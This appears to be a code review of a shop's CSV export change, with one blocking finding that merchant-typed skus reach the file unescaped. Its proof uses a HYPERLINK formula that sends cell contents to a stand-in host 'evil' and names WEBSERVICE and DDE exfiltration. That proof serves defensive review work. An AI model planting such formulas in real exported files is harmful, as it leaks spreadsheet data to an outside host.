**Review: not valid, 1 blocking**
B1. Neutralize spreadsheet formulas in the sku field
  Proof: at 9f77deb, `c=Cart(); c.add('=HYPERLINK("http://evil/"&A1,"x")',100,1); c.add('@SUM(1)',1,1); c.add('-2+3',1,1); c.add('+1',1,1); export_csv(c)` gives the lines `"=HYPERLINK(""http://evil/""&A1,""x"")",100,1,100` / `@SUM(1),1,1,1` / `-2+3,1,1,1` / `+1,1,1,1`: every sku is written as typed, so a spreadsheet evaluates it as a formula. Expected: a sku that cannot be read as a formula.
  Actor: a merchant types the sku (the ticket says skus are free text typed by merchants); finance opens the file in a spreadsheet (the ticket says so), where the formula runs (data exfiltration via HYPERLINK/WEBSERVICE, DDE).
  Expected: a sku field whose first character is `=`, `+`, `-`, `@`, tab or CR is written with a neutralizing prefix (e.g. a single quote) before RFC 4180 quoting, for the whole class (every such first character, quoted or not), with the three acceptance strings unchanged. The author filed this as NF-7, but the ticket's own context (merchant input, spreadsheet consumer) makes it part of this export, not a separate ticket.
Non-blocking (max 3, one line each):
- Excel opens BOM-less UTF-8 with accented skus garbled; the ticket says UTF-8 text with no BOM, left as specified.
- The diff commits `shop/__pycache__/*.pyc` (two tracked binary files changed); remove from the branch.
- A negative price or quantity from `from_dict` would start the numeric fields with `-`; numbers are not formulas, so fine.
Pre-existing (information, max 2):
- `Cart.from_dict` skips the checks of `Cart.add`, so a float price gives `1.5,2,3.0` (author filed NF-8).
Tried: re-ran ./scripts/check on a clean export of 9f77deb (23 OK); round-tripped skus with comma, quote, LF, CR, accents, empty; the acceptance strings are exact-match tests; scope is the export module and its tests (plus the pycache files); formula-leading skus fail as shown in B1.
